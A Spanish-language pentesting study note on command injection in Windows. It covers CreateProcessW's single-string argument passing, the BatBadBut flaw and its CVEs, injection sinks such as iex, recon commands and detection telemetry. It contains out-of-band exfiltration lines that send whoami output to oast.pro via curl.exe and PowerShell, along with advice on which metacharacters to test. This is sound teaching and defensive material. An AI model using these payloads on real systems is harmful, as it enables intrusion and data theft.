---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Command-Injection
Descripción: "Windows no tiene execve con array: CreateProcess recibe una cadena única, y esa asimetría rompe la defensa que en Linux funciona"
Fecha de actualización: 2026-12-11
Nota previa: "[[11 - Argument injection]]"
Nota siguiente: "[[13 - Telemetría y caza en Linux]]"
Area: "[[Command Injection.base|Command Injection]]"
---
Todo el sub-tema se ha escrito pensando en Linux, y la mayoría del material público hace lo mismo. Windows merece nota aparte porque <mark style="background: #FF5582A6;">la causa raíz es distinta a nivel de sistema operativo</mark>, no solo la sintaxis: la defensa que en Linux cierra el agujero —pasar los argumentos como array— en Windows es estructuralmente imposible.

# La asimetría de fondo: no existe `execve` con array

En Linux, `execve()` recibe un **vector de cadenas**. El kernel entrega al proceso hijo exactamente esos elementos, uno por argumento; no hay nada que reinterpretar y por eso un `; whoami` dentro de un elemento es solo texto.

En Windows, la API de creación de procesos es `CreateProcessW`, y su parámetro de argumentos es <mark style="background: #FFB86CA6;">`lpCommandLine`: **una sola cadena**</mark>. No hay forma de entregar argumentos separados al kernel.

```mermaid
flowchart LR
    A["Tu código:<br/>args = ['a','b c']"] --> B["Runtime:<br/>serializa a UNA cadena"]
    B --> C["CreateProcessW<br/>lpCommandLine"]
    C --> D["Proceso hijo:<br/>vuelve a parsear la cadena"]
    D --> E{"¿Quién parsea?"}
    E -->|"EXE con CRT de MS"| F["CommandLineToArgvW<br/>reglas de comillas y backslash"]
    E -->|".bat / .cmd"| G["cmd.exe<br/>OTRAS reglas: & | ^ %VAR%"]
    E -->|"EXE propio"| H["Las que decida<br/>su programador"]
```

<mark style="background: #8000E1A6;">La consecuencia es que en Windows siempre hay un *round-trip* array → cadena → array</mark>, y cada extremo puede aplicar reglas distintas. Toda la familia de fallos de esta nota vive en ese desacuerdo.

| Fase | Linux | Windows |
| - | - | - |
| Lo que recibe el kernel | Vector de cadenas | Una cadena |
| Quién separa los argumentos | Nadie: ya vienen separados | <mark style="background: #FFB8EBA6;">El proceso hijo, con sus propias reglas</mark> |
| ¿El array es defensa suficiente? | Sí | **No** si el hijo es `.bat`/`.cmd` |

# Las reglas de `CommandLineToArgvW`

El parseo "canónico" —el que usa el runtime de C de Microsoft y la mayoría de los `.exe`— lo implementa `CommandLineToArgvW`, y sus reglas de backslash son las que más confusión generan:

| Secuencia en la cadena | Resultado en el argumento |
| - | - |
| `2n` backslashes seguidos de `"` | `n` backslashes, y la `"` abre o cierra el modo entrecomillado |
| `2n+1` backslashes seguidos de `"` | `n` backslashes y una `"` **literal** |
| Backslashes no seguidos de `"` | Literales, tal cual |
| `""` dentro de un argumento entrecomillado | Una `"` literal |

Un runtime que quiera emular `execve` tiene que escapar para **estas** reglas. Y lo hacen bien: es la ruta que funciona.

> [!warning]+ El problema no es el escape, es que hay dos gramáticas
> `cmd.exe` **no** usa `CommandLineToArgvW`. Tiene su propio parseo, con metacaracteres propios —`&`, `|`, `^` como escape, `%VAR%` que se expande, `(` `)` para agrupar— y <mark style="background: #FF5582A6;">la contrabarra no es carácter de escape en `cmd.exe`</mark>. Un escape perfecto para la primera gramática no protege nada en la segunda.

# BatBadBut: por qué el array no basta para `.bat` y `.cmd`

Windows no puede ejecutar un script por lotes directamente: no es un binario. Cuando le pides arrancar un `.bat` o un `.cmd`, el sistema arranca en realidad `cmd.exe /c "script.bat ..."`. <mark style="background: #FFB86CA6;">Tus argumentos, cuidadosamente separados y escapados para `CommandLineToArgvW`, se reserializan y los parsea `cmd.exe`</mark> — con sus metacaracteres otra vez vivos.

Eso es **BatBadBut** (RyotaK, Flatt Security, abril de 2024), y afectó a la vez a las bibliotecas estándar de varios lenguajes porque todas cometían la misma suposición:

| CVE | Proyecto | Nota |
| - | - | - |
| [CVE-2024-24576](https://nvd.nist.gov/vuln/detail/CVE-2024-24576) | Rust `std` < 1.77.2 | <mark style="background: #FF5582A6;">CVSS 10.0</mark> — el escape de `Command` no cubría `cmd.exe` |
| CVE-2024-1874 | PHP (`proc_open` con array) | |
| CVE-2024-27980 | Node.js (`child_process`) | |
| CVE-2024-22423 | yt-dlp | |
| CVE-2024-3566 | Haskell `process` | |

> [!danger]+ Lo que esto cambia en el pentest
> Ante una aplicación web en Windows (IIS + ASP.NET, o Node/Python sobre Windows) que invoque un script por lotes:
> 1. <mark style="background: #FF5582A6;">El argumento "usamos paso de argumentos seguro, no concatenamos cadenas" **no cierra el agujero**</mark>. Pruébalo igual.
> 2. Los metacaracteres a probar son los de `cmd.exe`: `&`, `|`, `^` y `%`, no `;`.
> 3. La versión del runtime decide si está parcheado. `X-Powered-By`, el banner de errores o un endpoint de versión te la dan.
>
> Y en el informe, la recomendación correcta no es "escapad mejor": es **no invocar `.bat`/`.cmd` con entrada de usuario**, ni siquiera por array. Fuentes: [NVD CVE-2024-24576](https://nvd.nist.gov/vuln/detail/CVE-2024-24576) · [CERT/CC VU#123335](https://kb.cert.org/vuls/id/123335) · [Flatt Security — BatBadBut](https://flatt.tech/research/posts/batbadbut-you-cant-securely-execute-commands-on-windows/).

# Sinks de Windows: los que importan

| Sink | Tecnología | Clase |
| - | - | - |
| `Process.Start(string)` | .NET | La sobrecarga de **una cadena** parsea; la de `ProcessStartInfo` + `ArgumentList` separa |
| `cmd /c ...` explícito | Cualquiera | Command injection clásica, metacaracteres de `cmd` |
| `Invoke-Expression` / `iex` | PowerShell | <mark style="background: #FFB86CA6;">**Code** injection</mark>: ejecuta PowerShell arbitrario, no solo un comando |
| `&$variable` / `. $variable` | PowerShell | Operador de llamada sobre una cadena controlada |
| `[scriptblock]::Create($x)` | PowerShell | Compila y ejecuta código |
| `WScript.Shell.Run` / `.Exec` | VBScript, ASP clásico | Pasa por `cmd` |
| `xp_cmdshell` | MSSQL | El puente clásico de [[00 - Introducción a SQL Injection\|SQLi]] a RCE |
| `Start-Process -ArgumentList "cadena"` | PowerShell | Una cadena única se reparsea; un array es mejor (con el límite de arriba) |

<mark style="background: #ADCCFFA6;">`iex` es el sink más peligroso del lado Windows</mark> porque no necesitas metacaracteres de shell: cualquier expresión de PowerShell vale, incluida una descarga en memoria. Si en una revisión de código ves `Invoke-Expression` con algo que venga de una petición, es un hallazgo crítico sin más análisis.

> [!info]+ El paso de argumentos a binarios nativos de PowerShell también cambia
> PowerShell tiene su propia capa de reserialización al llamar a un `.exe`, históricamente inconsistente. PowerShell 7.2 introdujo la variable `$PSNativeCommandArgumentPassing` para controlarla, y <mark style="background: #FFB8EBA6;">el comportamiento depende de la versión y del valor configurado</mark>. Si auditas código PowerShell que invoca binarios con entrada de usuario, comprueba el valor en el objetivo (`$PSNativeCommandArgumentPassing`) antes de concluir si el escape es efectivo.

# Qué ejecutar una vez dentro

Los reflejos de Linux no sirven: no hay `/etc/passwd` ni `id`. La secuencia mínima para situarte, pensada para que quepa en un parámetro:

```powershell
whoami /all          # usuario, SID, grupos y privilegios en un solo comando
hostname             # nombre de máquina, para el informe
systeminfo           # versión, parches, dominio
net user /domain     # ¿es una máquina de dominio? cambia por completo el impacto
```

<mark style="background: #FF5582A6;">`whoami /all` es el comando con mejor relación información/longitud</mark>: te dice si corres como `IIS APPPOOL\<app>`, `NETWORK SERVICE` o algo con `SeImpersonatePrivilege` —que es la puerta a una escalada local trivial— en una sola ejecución.

Para exfiltrar sin subir nada, Windows 10 1803+ trae `curl.exe` y `tar.exe` de serie:

```powershell
curl.exe https://oast.pro/$(whoami)                      # callback OOB
powershell -c "iwr -Uri https://oast.pro/x -Method POST -Body (whoami)"
```

# Detección: lo que ve el defensor

Este eje importa más en Windows que en Linux, porque la telemetría es mucho más rica y la cadena de procesos es muy delatora.

| Señal | Dónde se ve |
| - | - |
| **Árbol de procesos anómalo**: `w3wp.exe` o `node.exe` → `cmd.exe` → `powershell.exe` | Sysmon **EID 1** (`ProcessCreate`), Security **EID 4688** con auditoría de línea de comandos activada |
| La línea de comandos completa, con tu payload | `EID 4688` / Sysmon EID 1, campo `CommandLine` |
| Código PowerShell **tras** deofuscar | PowerShell **EID 4104** (`ScriptBlockLogging`) — <mark style="background: #FF5582A6;">registra el script ya descodificado</mark> |
| Módulos y pipelines invocados | PowerShell EID 4103 (`ModuleLogging`) |
| El contenido pasado a `iex`, antes de ejecutarse | **AMSI** — lo inspecciona en memoria |
| Conexión de salida desde un proceso que nunca la hace | Sysmon EID 3 (`NetworkConnect`) |

> [!warning]+ `powershell -enc` y la ofuscación son contraproducentes aquí
> <mark style="background: #8000E1A6;">`ScriptBlockLogging` registra el script **después** de descodificarlo</mark>, así que un `-EncodedCommand` no oculta nada al defensor: solo añade una firma de "comando codificado" que es por sí misma una alerta de alta prioridad en cualquier SOC. Lo mismo con la salida de `Invoke-Obfuscation` ([[08 - Herramientas de evasión y ofuscación|nota 08]]). Contra un WAF la ofuscación ayuda; contra la telemetría de Windows, perjudica. <mark style="background: #FFB8EBA6;">Elige según quién te vigila en cada capa</mark>, y menciona la tensión en el informe.

El árbol de procesos es el detalle que conviene recordar: `w3wp.exe` lanzando `cmd.exe` <mark style="background: #FFB86CA6;">no tiene ninguna explicación legítima en la mayoría de aplicaciones</mark>, así que es una de las reglas de detección más fiables y baratas que existen. Si en un engagement de red team necesitas sigilo, el camino no es ofuscar ese `cmd.exe` sino evitar generarlo.

Con esto se cierra el sub-tema, desde la [[00 - Introducción a Command Injection|clasificación de la clase]] hasta el caso de Windows, que es donde la defensa "correcta" de la [[09 - Prevención de Command Injection|nota de prevención]] deja de ser suficiente.

> [!info]+ Fuentes de referencia
> - [Microsoft Learn — `CreateProcessW`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw) — `lpCommandLine` como cadena única.
> - [Microsoft Learn — `CommandLineToArgvW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-commandlinetoargvw) — las reglas de comillas y backslash.
> - [Flatt Security — BatBadBut](https://flatt.tech/research/posts/batbadbut-you-cant-securely-execute-commands-on-windows/) · [CERT/CC VU#123335](https://kb.cert.org/vuls/id/123335)
> - [Microsoft Learn — about_PowerShell_Logging / ScriptBlockLogging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) — EID 4103/4104.
> - [Sysmon — Event ID 1: Process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
